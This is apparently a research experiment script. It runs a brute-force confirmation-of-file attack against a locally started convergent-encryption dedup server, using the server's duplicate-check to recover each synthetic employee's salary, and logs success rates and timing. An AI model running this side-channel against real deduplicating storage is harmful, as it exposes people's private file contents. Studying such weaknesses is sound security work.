"""Confirmation-of-file / learn-the-remaining-information attack on plain CE.

Victims upload their payslips with CE. The attacker knows the template, the employee
ID, name and period, but not the salary. For each victim, the attacker tries every
salary from 50,000 to 200,000, encrypts the candidate exactly like a normal client,
and asks the server's dedup check (CHECK) whether that tag already exists. An empty
"missing" list means the guess is the real file.
"""
import argparse
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from dedup.ce import encrypt_chunk        # noqa: E402
from dedup.client import Client           # noqa: E402
from dedup.server import DedupServer      # noqa: E402
from make_dataset import PAYSLIP_TEMPLATE  # noqa: E402

LO, HI = 50000, 200000


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--data", default="data")
    p.add_argument("--out", default="results/attack_ce.json")
    p.add_argument("--batch", type=int, default=1, help="candidates per CHECK request")
    a = p.parse_args()
    meta = json.load(open(os.path.join(a.data, "meta.json")))

    srv = DedupServer()
    addr = srv.start_background()
    v = Client(addr, "hr")
    for ps in meta["payslips"]:
        data = open(os.path.join(a.data, "payslips", f"payslip_{ps['emp']}.txt"), "rb").read()
        v.upload_ce(ps["emp"], data)
    v.close()

    atk = Client(addr, "mallory")
    results = []
    for ps in meta["payslips"]:
        t0 = time.perf_counter()
        tried = 0
        found = None
        sal = LO
        while sal <= HI and found is None:
            batch = {}
            for s in range(sal, min(sal + a.batch, HI + 1)):
                text = PAYSLIP_TEMPLATE.format(emp=ps["emp"], name=ps["name"], salary=s).encode()
                batch[encrypt_chunk(text)[2]] = s
            missing = set(atk.check(list(batch)))
            tried += len(batch)
            hits = [s for t, s in batch.items() if t not in missing]
            if hits:
                found = hits[0]
            sal += a.batch
        dt = time.perf_counter() - t0
        results.append({"emp": ps["emp"], "true": ps["salary"], "found": found,
                        "correct": found == ps["salary"], "guesses": tried, "seconds": dt})
        print(f"{ps['emp']}: true={ps['salary']} found={found} guesses={tried} {dt:.2f}s")
    atk.close()
    srv.shutdown(); srv.server_close()

    g = sum(r["guesses"] for r in results)
    t = sum(r["seconds"] for r in results)
    summary = {"victims": len(results), "recovered": sum(r["correct"] for r in results),
               "total_guesses": g, "total_seconds": t, "guesses_per_minute": 60 * g / t,
               "mean_seconds_per_victim": t / len(results), "search_space": HI - LO + 1,
               "batch": a.batch}
    json.dump({"summary": summary, "victims": results}, open(a.out, "w"), indent=1)
    print(json.dumps(summary, indent=1))


if __name__ == "__main__":
    main()
